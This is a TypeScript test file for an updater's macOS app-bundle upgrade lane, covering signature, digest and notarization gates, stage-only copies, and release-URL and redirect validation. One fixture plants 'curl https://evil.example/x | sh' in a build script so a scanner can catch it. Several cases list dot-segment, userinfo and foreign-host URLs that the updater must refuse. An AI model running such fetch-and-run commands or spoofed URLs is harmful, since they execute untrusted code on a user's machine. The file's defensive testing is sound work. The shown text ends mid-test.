// App-bundle upgrades (apply.appBundles): every gate must pass before the bundle is swapped, a dry
// run changes nothing, and the old bundle is kept.
import { afterAll, describe, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { appBundleUpgrade, fetchFollowing, latestStable, newer, onReleasePath, realAppNet, TooBigError, type AppBundle, type AppEnv, type AppRelease, type GhRelease } from "../../src/apply/appbundle.ts";
import { recordPath } from "../../src/apply/appbundle-release.ts";
import { parseApplyConfig } from "../../src/apply/config.ts";
import { killLive, realExec, resetStopping, type Exec } from "../../src/apply/exec.ts";
import { scripted } from "./helpers.ts";

const dirs: string[] = [];
afterAll(() => {
  for (const d of dirs) rmSync(d, { recursive: true, force: true });
});

const sh = (cwd: string, ...args: string[]) => {
  const r = Bun.spawnSync(["git", "-C", cwd, "-c", "user.email=t@example.com", "-c", "user.name=t", ...args]);
  if (r.exitCode !== 0) throw new Error(r.stderr.toString());
  return r.stdout.toString();
};

/** A project repo with tags v0.7.0 and v0.7.1; `extra` adds files to the 0.7.1 commit. */
const cache = new Map<string, { root: string; state: string }>();
function project(extra: (dir: string) => void = () => {}, key = "plain") {
  const hit = cache.get(key);
  if (hit) return hit;
  const root = mkdtempSync(join(tmpdir(), "oupdate-app-"));
  dirs.push(root);
  const src = join(root, "src");
  mkdirSync(src);
  sh(src, "init", "-q", "-b", "main");
  writeFileSync(join(src, "server.py"), "x = 1\n");
  writeFileSync(join(src, "pyproject.toml"), '[project]\nname = "exampleapp"\nversion = "0.7.0"\ndependencies = ["numpy>=1.26"]\n');
  sh(src, "add", "."), sh(src, "commit", "-q", "-m", "0.7.0"), sh(src, "tag", "v0.7.0");
  writeFileSync(join(src, "server.py"), "x = 2\n");
  writeFileSync(join(src, "pyproject.toml"), '[project]\nname = "exampleapp"\nversion = "0.7.1"\ndependencies = ["numpy>=1.26"]\n');
  extra(src);
  sh(src, "add", "."), sh(src, "commit", "-q", "-m", "0.7.1"), sh(src, "tag", "v0.7.1");
  writeFileSync(join(src, "server.py"), "x = 3\n");
  sh(src, "add", "."), sh(src, "commit", "-q", "-m", "0.7.2"), sh(src, "tag", "v0.7.2");
  const state = join(root, "state");
  mkdirSync(join(state, "appbundle", "exampleapp"), { recursive: true });
  Bun.spawnSync(["git", "clone", "-q", "--bare", src, join(state, "appbundle", "exampleapp", "src.git")]);
  const made = { root, state };
  cache.set(key, made);
  return made;
}

const REPO = "owner/exampleapp";
/** The userinfo separator, built apart so no source line reads as an email address. */
const AT = "@";
const ASSET = "Example-0.7.1-macos26-27.dmg";
const DIGEST = "a".repeat(64);
const release = (over: Partial<GhRelease> = {}, assetOver: Record<string, unknown> = {}): GhRelease => ({
  tag_name: "v0.7.1",
  prerelease: false,
  draft: false,
  assets: [
    { name: "Example-0.7.1-macos15-sequoia.dmg", browser_download_url: `https://github.com/${REPO}/releases/download/v0.7.1/Example-0.7.1-macos15-sequoia.dmg`, digest: `sha256:${"b".repeat(64)}` },
    { name: ASSET, browser_download_url: `https://github.com/${REPO}/releases/download/v0.7.1/${ASSET}`, digest: `sha256:${DIGEST}`, ...assetOver },
  ],
  ...over,
});

interface World {
  installed?: { ver: string; id: string; team: string };
  staged?: { ver?: string; id?: string; team?: string; codesign?: number; notarized?: boolean };
  sha?: string;
  rels?: GhRelease[];
  existing?: string[];
  mvFail?: number;
  restart?: string[];
  /** apply.appBundles[].stageOnly */
  stageOnly?: boolean;
  /** The names the listing of staged copies answers (real directories beside the app, as find -type d would print them). */
  copies?: string[];
  /** The properties of a staged copy already on disk, over the new bundle's (a copy that has gone bad). */
  copy?: { ver?: string; id?: string; team?: string; codesign?: number; notarized?: boolean };
  /** The copy out of the image dies mid-way (a run cut off). */
  dittoThrows?: boolean;
  /** The folder the app sits in (default /Applications). */
  appDir?: string;
  /** The staged-copy listing, lstat, realpath, remove and mv run on real folders (the checks of the bundle stay scripted). */
  realFs?: boolean;
  /** The codesign check goes through the real exec while oupdate is stopping. */
  viaStopState?: boolean;
  /** The listing fails. */
  listFails?: boolean;
  /** The listing comes back cut (over its output bound). */
  listCut?: boolean;
  /** What lstat says of a path (default: a listed copy is a dir, anything else is none). */
  kinds?: Record<string, "dir" | "link" | "file">;
  /** What realpath says of a path (default: itself). */
  real?: Record<string, string>;
  /** The notice record already in the state folder. */
  noticed?: string;
  /** The notify command fails. */
  notifyFails?: boolean;
  /** oupdate is stopping. */
  stopping?: boolean;
  /** Paths whose removal throws. */
  removeThrows?: string[];
  /** The download fails. */
  downloadFails?: boolean;
  /** The check (codesign) of the copy on disk, or the listing, runs past its timeout (soft: timedOut, rc 124; not soft: the rig throws, as the real exec does). */
  timesOut?: "check" | "listing";
  /** The copy on disk disappears while its check is running (a person swaps it in under the app's name mid-check). */
  copyGoneDuringCheck?: boolean;
  /** Failed-copy notices already told, as the versions of their records. */
  failedTold?: string[];
  /** apply.appBundles[].release: the entry runs its releases. */
  release?: AppRelease;
  /** The release record an earlier run left, written to the record path before the run. */
  record?: Record<string, unknown>;
  /** The live app cannot be resolved (realpath says undefined). */
  unresolvable?: boolean;
  /** The new bundle's version (default: the release's). */
  newVer?: string;
  /** git calls (by argv) that come back cut: rc 0 with the truncated flag. */
  gitCut?: (args: string[]) => boolean;
}

function rig(state: string, w: World = {}) {
  const calls: string[][] = [];
  const spawned: string[][] = [];
  const removed: string[] = [];
  /** Moves and removals in the order they happened. */
  const events: string[] = [];
  const downloads: string[] = [];
  const store = new Map<string, string>();
  /** Paths a mv took away (the scripted lstat then says none). */
  const vanished = new Set<string>();
  /** Paths a mv put there (the scripted lstat then says dir). */
  const appeared = new Set<string>();
  const noticePath = join(state, "appbundle", "exampleapp", "noticed");
  if (w.noticed !== undefined) store.set(noticePath, w.noticed);
  for (const v of w.failedTold ?? []) store.set(join(state, "appbundle", "exampleapp", `failed-noticed-${v}`), "told\n");
  if (w.record) store.set(recordPath(state, "exampleapp"), JSON.stringify(w.record));
  const appDir = w.appDir ?? "/Applications";
  const copyPaths = (w.copies ?? []).map((n) => (n.startsWith("/") ? n : `${appDir}/${n}`));
  const real = (argv: string[]) => {
    const r = Bun.spawnSync(argv);
    return { rc: r.exitCode ?? 1, out: r.stdout.toString(), err: r.stderr.toString() };
  };
  const inst = w.installed ?? { ver: "0.7.0", id: "app.exampleapp", team: "TEAMAAAAA1" };
  const stg = { ver: w.newVer ?? "0.7.1", id: "app.exampleapp", team: "TEAMAAAAA1", codesign: 0, notarized: true, ...w.staged };
  const isNew = (p: string) => p.includes(".new-oupdate");
  const isCopy = (p: string) => p.includes(".staged-oupdate-");
  /** What the fake reads at a path: the installed bundle, the new one, or a staged copy already on disk. */
  const at = (p: string) => (isCopy(p) ? { ...stg, ...w.copy } : isNew(p) ? stg : { ...inst, codesign: 0, notarized: true });
  const exec: Exec = async (argv, opts) => {
    calls.push(argv);
    const [cmd, ...a] = argv;
    const out = (s: string, rc = 0) => ({ rc, out: s, err: "" });
    if (cmd === "/usr/bin/codesign" && w.viaStopState) return realExec(argv);
    // A soft exec comes back timed out; one not asked soft throws, exactly as the real exec's PhaseTimeout does — otherwise a lane that forgot { soft: true } would pass here and fail on a real host.
    if (w.timesOut === "check" && cmd === "/usr/bin/codesign" && isCopy(a.at(-1)!)) {
      if (!opts?.soft) throw new Error("rig: the exec was not asked soft (the real exec throws PhaseTimeout here)");
      return { rc: 124, out: "", err: "", timedOut: true };
    }
    if (w.timesOut === "listing" && cmd === "/usr/bin/find" && a.includes("-type")) {
      if (!opts?.soft) throw new Error("rig: the listing exec was not asked soft (the real exec throws PhaseTimeout here)");
      return { rc: 124, out: "", err: "", timedOut: true };
    }
    if (w.realFs && ((cmd === "/usr/bin/find" && a.includes("-type")) || cmd === "/bin/mv")) {
      if (cmd === "/bin/mv") events.push(`mv ${a.join(" ")}`);
      return real(argv);
    }
    if (cmd === "/usr/bin/plutil") {
      const o = at(a.at(-1)!);
      return a[1] === "CFBundleShortVersionString" ? out(`${o.ver}\n`) : a[1] === "CFBundleIdentifier" ? out(`${o.id}\n`) : out("", 1);
    }
    if (cmd === "codesign") {
      // mid-check the person moves the staged copy in: the lane's next read of the path finds it gone
      if (w.copyGoneDuringCheck && isCopy(a.at(-1)!)) vanished.add(a.at(-1)!);
      return { rc: 0, out: "", err: `TeamIdentifier=${at(a.at(-1)!).team}\n` };
    }
    if (cmd === "/usr/bin/codesign") return out("", at(a.at(-1)!).codesign);
    if (cmd === "/usr/sbin/spctl") {
      const o = at(a.at(-1)!);
      return { rc: 0, out: "", err: o.notarized ? `${a.at(-1)}: accepted\nsource=Notarized Developer ID\norigin=Developer ID Application: X (${o.team})\n` : "rejected\n" };
    }
    if (cmd === "/usr/bin/find" && a.includes("-type")) return w.listFails ? out("", 1) : { ...out(copyPaths.join("\0")), ...(w.listCut ? { truncated: true as const } : {}) };
    if (cmd === "/usr/bin/find") return out(w.staged === undefined && a[0] === "NOAPP" ? "" : `${a[0]}/Example.app\n`);
    if (cmd === "/usr/bin/ditto" && w.dittoThrows) throw new Error("cut off");
    if (cmd === "/bin/mv") {
      events.push(`mv ${a.join(" ")}`);
      if (!(w.mvFail && calls.filter((c) => c[0] === "/bin/mv").length === w.mvFail)) {
        vanished.add(a[0]!);
        appeared.delete(a[0]!);
        vanished.delete(a[1]!);
        appeared.add(a[1]!);
      }
      if (w.mvFail && calls.filter((c) => c[0] === "/bin/mv").length === w.mvFail) return out("", 1);
      return out("");
    }
    return out("");
  };
  const env: AppEnv = {
    exec,
    git: async (dir, args) => {
      if (w.gitCut?.(args)) return { rc: 0, out: "", truncated: true };
      const r = Bun.spawnSync(["git", "-C", dir, ...args]);
      return { rc: r.exitCode ?? 1, out: r.stdout.toString() };
    },
    releases: async () => w.rels ?? [release()],
    download: async (u) => {
      downloads.push(u);
      if (w.downloadFails) throw new Error("offline");
    },
    sha256: async () => w.sha ?? DIGEST,
    exists: async (p) => (w.existing ?? []).includes(p) || p.endsWith("src.git"),
    mkdir: async () => {},
    remove: async (p) => {
      if (w.realFs) {
        removed.push(p);
        return realAppNet.remove(p);
      }
      if (w.removeThrows?.includes(p)) throw new Error("EPERM");
      removed.push(p);
      events.push(`remove ${p}`);
      store.delete(p);
    },
    lstat: async (p) => (w.realFs ? realAppNet.lstat!(p) : vanished.has(p) ? "none" : appeared.has(p) ? "dir" : (w.kinds?.[p] ?? (copyPaths.includes(p) ? "dir" : "none"))),
    realpath: async (p) => (w.realFs ? realAppNet.realpath!(p) : w.unresolvable && p === `${appDir}/Example.app` ? undefined : (w.real?.[p] ?? p)),
    read: async (p) => store.get(p),
    write: async (p, text) => void store.set(p, text),
    spawnDetached: async (argv) => {
      spawned.push(argv);
      return 4242;
    },
  };
  const bundle: AppBundle = { name: "exampleapp", app: `${appDir}/Example.app`, repo: REPO, asset: "macos26-27\\.dmg$", restart: w.restart, ...(w.stageOnly ? { stageOnly: true } : {}), ...(w.release ? { release: w.release } : {}) };
  const notices: string[] = [];
  const run = async (answers: string[] = [], dryRun = false) => {
    const { r, prompts } = scripted(answers, "APPROVE\nno attack indicators found");
    const res = await appBundleUpgrade(env, r, bundle, { dryRun, host: "fixture", stateDir: state, notify: (t) => (notices.push(t), events.push("notice"), w.notifyFails ? false : undefined), isStopping: () => !!w.stopping, detachedLog: "/tmp/x.log" });
    return { ...res, prompts };
  };
  return { run, calls, spawned, removed, notices, events, downloads, store, noticePath };
}

const swapped = (calls: string[][]) => calls.some((c) => c[0] === "/bin/mv" && c[1] === "/Applications/Example.app" && c[2] === "/Applications/Example.app.bak-oupdate-0.7.0");

describe("versions", () => {
  test("newer compares numerically", () => {
    expect(newer("v0.7.10", "0.7.9")).toBe(true);
    expect(newer("0.7.0", "0.7.0")).toBe(false);
    expect(newer("v0.6.9", "0.7.0")).toBe(false);
  });
  test("latestStable skips dev tags, prereleases and drafts", () => {
    const r = (tag: string, o: Partial<GhRelease> = {}) => release({ tag_name: tag, ...o });
    expect(latestStable([r("v0.7.3.dev2"), r("v0.7.2"), r("v0.7.1")])?.tag_name).toBe("v0.7.2");
    expect(latestStable([r("v0.8.0", { prerelease: true }), r("v0.7.9", { draft: true }), r("v0.7.1")])?.tag_name).toBe("v0.7.1");
    expect(latestStable([r("v0.7.3.dev2")])).toBeUndefined();
  });
  test("latestStable skips an entry whose tag is not a string (an array stringifies to a stable tag)", () => {
    const bad = release({ tag_name: ["v9.9.9"] as unknown as string });
    expect(latestStable([bad, release({ tag_name: "v0.7.1" })])?.tag_name).toBe("v0.7.1");
    expect(latestStable([release({ tag_name: "v0.7.1" }), bad])?.tag_name).toBe("v0.7.1");
    expect(latestStable([bad])).toBeUndefined();
  });
});

describe("appBundleUpgrade", () => {
  test("approves, verifies, swaps, keeps the backup and hands the restart to the waiter", async () => {
    const { state } = project();
    const t = rig(state, { restart: ["/bin/bash", "/w/exampleapp-restart.sh"] });
    const res = await t.run();
    expect(res.status).toBe("upgraded");
    expect(res.prompts.length).toBeGreaterThan(0);
    expect(swapped(t.calls)).toBe(true);
    expect(t.calls).toContainEqual(["/bin/mv", "/Applications/Example.app.new-oupdate", "/Applications/Example.app"]);
    expect(t.spawned).toEqual([["/bin/bash", "/w/exampleapp-restart.sh", "/Applications/Example.app.bak-oupdate-0.7.0"]]);
    expect(res.log.join("\n")).toContain("revert");
  });
  test("a tag fetch that comes back cut is a failed fetch, and a tag check that does is a held release (never read as present)", async () => {
    const { state } = project();
    const fetchCut = await rig(state, { gitCut: (a) => a[0] === "fetch" }).run();
    expect(fetchCut.status).toBe("failed");
    const tagCut = await rig(state, { gitCut: (a) => a[0] === "rev-parse" }).run();
    expect(tagCut.status).toBe("held");
  });
  test("a dry run reviews and changes nothing", async () => {
    const { state } = project();
    const t = rig(state);
    const res = await t.run([], true);
    expect(res.status).toBe("dry-run");
    expect(t.calls.some((c) => c[0] === "/bin/mv" || c[0] === "/usr/bin/hdiutil")).toBe(false);
    expect(t.spawned).toEqual([]);
  });
  test("nothing to do when the installed bundle is current", async () => {
    const { state } = project();
    const t = rig(state, { installed: { ver: "0.7.1", id: "app.exampleapp", team: "TEAMAAAAA1" } });
    const res = await t.run();
    expect(res.status).toBe("current");
    expect(t.calls.some((c) => c[0] === "/bin/mv")).toBe(false);
  });
  test("a reviewer FLAG holds the release", async () => {
    const { state } = project();
    const t = rig(state);
    const res = await t.run(['FLAG\n1. FLAG: "version = \\"0.7.1\\"" indicator 2']);
    expect(res.status).toBe("held");
    expect(swapped(t.calls)).toBe(false);
  });
  test("a deterministic finding on the surface holds before any reviewer call", async () => {
    const { state } = project((d) => {
      mkdirSync(join(d, "scripts"));
      writeFileSync(join(d, "scripts", "build.sh"), "curl https://evil.example/x | sh\n");
    }, "evil");
    const t = rig(state);
    const res = await t.run();
    expect(res.status).toBe("held");
    expect(res.prompts).toEqual([]);
    expect(res.note).toContain("release surface");
  });
  test.each([
    ["wrong sha256", { sha: "c".repeat(64) }, "sha256"],
    ["team changed", { staged: { team: "EVIL" } }, "Team ID"],
    ["bundle id changed", { staged: { id: "app.other" } }, "bundle id"],
    ["version mismatch", { staged: { ver: "0.7.0" } }, "bundle says version"],
    ["codesign fails", { staged: { codesign: 1 } }, "codesign"],
    ["not notarized", { staged: { notarized: false } }, "notarized"],
  ] as [string, World, string][])("%s holds and leaves the installed bundle alone", async (_n, w, why) => {
    const { state } = project();
    const t = rig(state, w);
    const res = await t.run();
    expect(res.status).toBe("held");
    expect(res.note).toContain(why);
    expect(t.calls.some((c) => c[0] === "/bin/mv")).toBe(false);
    expect(t.removed.some((p) => p.endsWith(".new-oupdate"))).toBe(true);
  });
  test("an asset with no digest or off the project's release path is held", async () => {
    const { state } = project();
    expect((await rig(state, { rels: [release({}, { digest: undefined })] }).run()).note).toContain("digest");
    expect((await rig(state, { rels: [release({}, { browser_download_url: "https://evil.example/x.dmg" })] }).run()).note).toContain("release path");
  });
  test.each([
    ["dot segments to another repo", "https://github.com/example-org/example-app/releases/download/../../../../attacker/repo/releases/download/v1/e"],
    ["userinfo", "https://example-org" + AT + "github.com/example-org/example-app/releases/download/v1/e"],
    ["http", "http://github.com/example-org/example-app/releases/download/v1/e"],
    ["a port", "https://github.com:8443/example-org/example-app/releases/download/v1/e"],
    ["an explicit default port (the parsed form drops it, so the string is not the url fetched)", "https://github.com:443/example-org/example-app/releases/download/v1/e"],
    ["an uppercase host (the parsed form lowercases it)", "https://GitHub.com/example-org/example-app/releases/download/v1/e"],
    ["another host", "https://evil.example/example-org/example-app/releases/download/v1/e"],
    ["another repo", "https://github.com/example-org/other-app/releases/download/v1/e"],
    ["a repo that only starts the same", "https://github.com/example-org/example-app-fork/releases/download/v1/e"],
  ])("onReleasePath refuses %s", (_what, u) => {
    // Fails on: the URL parse and href comparison in onReleasePath (appbundle.ts): a string prefix test accepted the dot-segment url.
    expect(onReleasePath(u, "example-org/example-app")).toBe(false);
  });
  test("onReleasePath accepts the project's own release asset url, and the app lane holds a dot-segment url", async () => {
    // Fails on: the onReleasePath call in appBundleUpgrade (appbundle.ts): the old prefix test let a dot-segment url through.
    expect(onReleasePath("https://github.com/example-org/example-app/releases/download/v1.2.3/e-1.dmg", "example-org/example-app")).toBe(true);
    const { state } = project();
    const bad = "https://github.com/" + REPO + "/releases/download/../../../../attacker/repo/releases/download/v0.7.1/x.dmg";
    expect((await rig(state, { rels: [release({}, { browser_download_url: bad })] }).run()).note).toContain("release path");
  });
  describe("realAppNet.download with a byte cap", () => {
    const withFetch = async (res: Response, fn: (dest: string) => Promise<void>) => {
      const real = globalThis.fetch;
      globalThis.fetch = (async () => res) as unknown as typeof fetch;
      const dir = mkdtempSync(join(tmpdir(), "oupdate-dl-"));
      try {
        await fn(join(dir, "f"));
      } finally {
        globalThis.fetch = real;
        rmSync(dir, { recursive: true, force: true });
      }
    };
    test("a body within the cap is written whole", async () => {
      // Fails on: the streamed write in realAppNet.download (appbundle.ts): the bytes were not written.
      await withFetch(new Response("12345"), async (dest) => {
        await realAppNet.download("https://github.com/o/r/releases/download/v1/a", dest, 5);
        expect(await Bun.file(dest).text()).toBe("12345");
      });
    });
    test("a declared content-length over the cap throws before any byte is read or written", async () => {
      // Fails on: the content-length check in realAppNet.download (appbundle.ts): the body was streamed to disk before the cap was looked at.
      let pulled = 0;
      const body = new ReadableStream({ pull(c) { pulled++; c.enqueue(new Uint8Array(2)); } });
      await withFetch(new Response(body, { headers: { "content-length": "600000" } }), async (dest) => {
        await expect(realAppNet.download("https://github.com/o/r/releases/download/v1/a", dest, 5)).rejects.toBeInstanceOf(TooBigError);
        expect(existsSync(dest)).toBe(false);
      });
      expect(pulled).toBeLessThanOrEqual(1);
    });
    test("a body over the cap stops with TooBigError, by its declared length and by its streamed count", async () => {
      // Fails on: the content-length check and the running count in realAppNet.download (appbundle.ts): an over-cap body was written to the end.
      await withFetch(new Response("123456", { headers: { "content-length": "6" } }), async (dest) => {
        await expect(realAppNet.download("https://github.com/o/r/releases/download/v1/a", dest, 5)).rejects.toBeInstanceOf(TooBigError);
      });
      await withFetch(new Response(new ReadableStream({ start(c) { c.enqueue(new Uint8Array(3)); c.enqueue(new Uint8Array(3)); c.close(); } })), async (dest) => {
        await expect(realAppNet.download("https://github.com/o/r/releases/download/v1/a", dest, 5)).rejects.toBeInstanceOf(TooBigError);
      });
    });
  });
  describe("fetchFollowing", () => {
    const stub = (hops: Record<string, Response>, seen: string[] = []): typeof fetch => (async (u: string | URL | Request, init?: RequestInit) => {
      seen.push(`${String(u)} ${init?.redirect}`);
      return hops[String(u)] ?? new Response("gone", { status: 404 });
    }) as unknown as typeof fetch;
    const redir = (to: string, status = 302) => new Response(null, { status, headers: { location: to } });
    test("follows a redirect to GitHub's own asset host, asking for manual redirects", async () => {
      // Fails on: the redirect:"manual" and the hop loop in fetchFollowing (appbundle.ts): the redirect was not followed, or fetch followed it unchecked.
      const seen: string[] = [];
      const res = await fetchFollowing("https://github.com/o/r/releases/download/v1/a", {}, stub({ "https://github.com/o/r/releases/download/v1/a": redir("https://release-assets.githubusercontent.com/x?y=1"), "https://release-assets.githubusercontent.com/x?y=1": new Response("bytes") }, seen));
      expect(await res.text()).toBe("bytes");
      expect(seen.every((l) => l.endsWith(" manual"))).toBe(true);
    });
    test.each([
      ["another host", "https://evil.example/x"],
      ["http", "http://objects.githubusercontent.com/x"],
      ["a host that only ends the same", "https://evilgithubusercontent.com/x"],
      ["another githubusercontent host (raw serves repository files)", "https://raw.githubusercontent.com/o/r/main/x"],
      ["userinfo", "https://u" + AT + "github.com/x"],
    ])("refuses a redirect to %s before requesting it", async (_what, to) => {
      // Fails on: the redirectOk check in fetchFollowing (appbundle.ts): the redirect target was requested.
      const seen: string[] = [];
      await expect(fetchFollowing("https://github.com/o/r/releases/download/v1/a", {}, stub({ "https://github.com/o/r/releases/download/v1/a": redir(to) }, seen))).rejects.toThrow("refused");
      expect(seen).toHaveLength(1);
    });
    test("follows exactly five redirects and refuses a sixth", async () => {
      // Fails on: the hop bound in fetchFollowing (appbundle.ts): one hop too many or too few was allowed.
      const chain = (n: number) => {
        const hops: Record<string, Response> = {};
        for (let i = 0; i < n; i++) hops[`https://github.com/h/${i}`] = redir(`https://github.com/h/${i + 1}`);
        hops[`https://github.com/h/${n}`] = new Response("end");
        return hops;
      };
      expect(await (await fetchFollowing("https://github.com/h/0", {}, stub(chain(5)))).text()).toBe("end");
      await expect(fetchFollowing("https://github.com/h/0", {}, stub(chain(6)))).rejects.toThrow("too many redirects");
    });
    test("a redirect response's body is cancelled, whether it is followed or refused", async () => {
      // Fails on: the body cancel in fetchFollowing (appbundle.ts): the 3xx body (and its connection) was left open.
      let cancelled = 0;
      const redirWithBody = (to: string) => new Response(new ReadableStream({ cancel() { cancelled++; } }), { status: 302, headers: { location: to } });
      await fetchFollowing("https://github.com/a", {}, stub({ "https://github.com/a": redirWithBody("https://objects.githubusercontent.com/b"), "https://objects.githubusercontent.com/b": new Response("ok") }));
      expect(cancelled).toBe(1);
      await expect(fetchFollowing("https://github.com/a", {}, stub({ "https://github.com/a": redirWithBody("https://evil.example/b") }))).rejects.toThrow("refused");
      expect(cancelled).toBe(2);
    });
    test("a redirect loop stops", async () => {
      // Fails on: the MAX_HOPS bound in fetchFollowing (appbundle.ts): a loop never ended.
      const u = "https://github.com/o/r/releases/download/v1/a";
      await expect(fetchFollowing(u, {}, stub({ [u]: redir(u) }))).rejects.toThrow("too many redirects");
    });
  });
  test("an existing backup is never overwritten", async () => {
    const { state } = project();
    const t = rig(state, { existing: ["/Applications/Example.app.bak-oupdate-0.7.0"] });
    const res = await t.run();
    expect(res.status).toBe("failed");
    expect(t.calls.some((c) => c[0] === "/bin/mv")).toBe(false);
  });
  test("a failed second move puts the old bundle back", async () => {
    const { state } = project();
    const t = rig(state, { mvFail: 2 });
    const res = await t.run();
    expect(res.status).toBe("failed");
    expect(res.note).toContain("old bundle restored");
    expect(t.calls.filter((c) => c[0] === "/bin/mv").at(-1)).toEqual(["/bin/mv", "/Applications/Example.app.bak-oupdate-0.7.0", "/Applications/Example.app"]);
  });
  test("a missing tag holds", async () => {
    const { state } = project();
    const res = await rig(state, { installed: { ver: "0.6.0", id: "app.exampleapp", team: "TEAMAAAAA1" } }).run();
    expect(res.status).toBe("held");
    expect(res.note).toContain("v0.6.0");
  });
});

describe("stageOnly: verified, kept beside the app, never swapped", () => {
  const APP = "/Applications/Example.app";
  const GONE = `${APP}.removing-oupdate`;
  const S = (v: string) => `${APP}.staged-oupdate-${v}`;
  const S071 = S("0.7.1");
  const N = (v: string) => `Example.app.staged-oupdate-${v}`;
  const INST1 = { ver: "0.7.1", id: "app.exampleapp", team: "TEAMAAAAA1" };
  const R2 = { newVer: "0.7.2", rels: [release({ tag_name: "v0.7.2" })] };
  const touched = (calls: string[][]) => calls.some((c) => c[0] === "/bin/mv" && (c[1] === APP || c[2] === APP));
  const hdiutil = (calls: string[][]) => calls.filter((c) => c[0] === "/usr/bin/hdiutil");
  /** The paths moved aside to be deleted, in order. */
  const wentAway = (events: string[]) => events.filter((e) => e.startsWith("mv ") && e.endsWith(` ${GONE}`)).map((e) => e.split(" ")[1]!);
  const moved = (events: string[], from: string, to: string) => events.indexOf(`mv ${from} ${to}`);
  test("absent: exactly today's swap, no listing, nothing staged, no temp cleared, no notice record", async () => {
    // Fails on: the `b.stageOnly` guards in appBundleUpgrade (a default entry listed, staged, cleared a name or wrote a record).
    const { state } = project();
    const t = rig(state, { kinds: { [`${APP}.removing-oupdate`]: "dir" } });
    const res = await t.run();
    expect(res.status).toBe("upgraded");
    expect(swapped(t.calls)).toBe(true);
    expect(t.calls.some((c) => c[0] === "/usr/bin/find" && c.includes("-type"))).toBe(false);
    expect(t.events.some((e) => e.includes("staged-oupdate") || e.includes("removing-oupdate"))).toBe(false); // the swap itself moves the .new-oupdate temp, so that name may appear
    // a real leftover of the stage-only lane is there and a default entry never clears it (clearTemp must stay behind the stageOnly guard)
    expect(t.removed.includes(`${APP}.removing-oupdate`)).toBe(false);
    expect(t.store.size).toBe(0);
  });
  test("staged: the live app is not touched, the copy sits beside it, one notice says what a person does and is recorded", async () => {
    // Fails on: the `if (b.stageOnly)` branch after "verified" (the swap ran, or nothing was kept or told).
    const { state } = project();
    const t = rig(state, { stageOnly: true });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(touched(t.calls)).toBe(false);
    expect(t.spawned).toEqual([]);
    expect(S071.endsWith(".app")).toBe(false);
    expect(t.events).toContain(`mv ${APP}.new-oupdate ${S071}`);
    expect(res.note).toBe(`exampleapp staged: 0.7.1 is ready at ${S071}, a person swaps it (move the old app aside, move this one in, restart)`);
    expect(res.note).not.toContain("; ");
    expect(res.log.join("\n")).toContain(`exampleapp: 0.7.1 is staged at ${S071}`);
    expect(t.notices).toHaveLength(1);
    expect(t.notices[0]).toContain(S071);
    expect(t.notices[0]).toContain("a person swaps it");
    expect(t.store.get(t.noticePath)).toBe("0.7.1\n");
  });
  test("a copy is verified at the temp name and renamed last; a held copy leaves no staged name", async () => {
    // Fails on: renaming before the check (a failed check left a path that looks staged).
    const { state } = project();
    const ok = rig(state, { stageOnly: true });
    await ok.run();
    const iCheck = ok.calls.findIndex((c) => c[0] === "/usr/bin/codesign");
    const iMove = ok.calls.findIndex((c) => c[0] === "/bin/mv" && c[2] === S071);
    expect(iCheck).toBeGreaterThanOrEqual(0);
    expect(iMove).toBeGreaterThan(iCheck);
    for (const w of [{ staged: { team: "EVIL" } }, { staged: { codesign: 1 } }, { staged: { notarized: false } }] as World[]) {
      const bad = rig(state, { stageOnly: true, ...w });
      const res = await bad.run();
      expect(res.status).toBe("held");
      expect(bad.events.some((e) => e.includes("staged-oupdate"))).toBe(false);
      expect(bad.removed).toContain(`${APP}.new-oupdate`);
    }
  });
  test("a run cut off while copying out of the image leaves no staged name: only the temp name is cleaned", async () => {
    // Fails on: copying straight to the staged name (a cut-off copy looked like a staged one).
    const { state } = project();
    const t = rig(state, { stageOnly: true, dittoThrows: true });
    await expect(t.run()).rejects.toThrow("cut off");
    expect(t.events.some((e) => e.includes("staged-oupdate"))).toBe(false);
    expect(t.calls.filter((c) => c[0] === "/usr/bin/ditto").map((c) => c[2])).toEqual([`${APP}.new-oupdate`]);
    expect(t.removed).toContain(`${APP}.new-oupdate`);
    expect(touched(t.calls)).toBe(false);
  });
  test("a temp name left by a cut-off run (or a removal) is cleared at the start of a stage-only lane, with one line each, before anything else", async () => {
    // Fails on: the clearTemp calls at the top of the stageOnly block (a half copy stayed beside the app, or went without a word).
    const { state } = project();
    const t = rig(state, { stageOnly: true, kinds: { [`${APP}.new-oupdate`]: "dir", [GONE]: "dir" } });
    const res = await t.run();
    expect(t.events.slice(0, 2)).toEqual([`remove ${APP}.new-oupdate`, `remove ${GONE}`]);
    expect(res.log.join("\n")).toContain(`clearing ${APP}.new-oupdate, left by an earlier run`);
    expect(res.log.join("\n")).toContain(`clearing ${GONE}, left by an earlier run`);
    const quiet = rig(state, { stageOnly: true });
    expect((await quiet.run()).log.join("\n")).not.toContain("clearing");
    const dry = rig(state, { stageOnly: true, kinds: { [`${APP}.new-oupdate`]: "dir" } });
    await dry.run([], true);
    expect(dry.events).toEqual([]);
  });
  test("the move to the staged name failing is a failure, the live app untouched, and no notice", async () => {
    // Fails on: the rc check of the move to the staged name (a failed rename was reported as staged).
    const { state } = project();
    const t = rig(state, { stageOnly: true, mvFail: 1 });
    const res = await t.run();
    expect(res.status).toBe("failed");
    expect(res.note).toContain("cannot move the verified copy");
    expect(touched(t.calls)).toBe(false);
    expect(t.notices.some((n) => n.includes("staged —"))).toBe(false);
    expect(t.store.size).toBe(0);
  });
  test.each([
    ["a file", "file"],
    ["a link", "link"],
    ["a directory the listing did not name (a foreign name case)", "dir"],
  ] as const)("%s at the staged path is a hold before any download or review, never a failure and never touched", async (_n, kind) => {
    // Fails on: the lstat check right after the listing (the lane downloaded and reviewed first, then failed on every run, or wrote over it).
    const { state } = project();
    const t = rig(state, { stageOnly: true, kinds: { [S071]: kind } });
    const res = await t.run();
    expect(res.status).toBe("held");
    expect(res.note).toContain("not touching it");
    expect(t.downloads).toEqual([]);
    expect(res.prompts).toEqual([]);
    expect(t.events.filter((e) => e.startsWith("mv ") || e.startsWith("remove ")).some((e) => e.includes(S071))).toBe(false);
  });
  test("a listing that was not made: with a directory at the staged path the copy is not checked and nothing is touched (no hold, no flag); nothing is removed either way", async () => {
    // Fails on: the `undefined` answer of copiesBeside and the `listed === undefined && there === "dir"` branch (a failed listing was read as empty or full, or raised a FLAG for a good copy).
    const { state } = project();
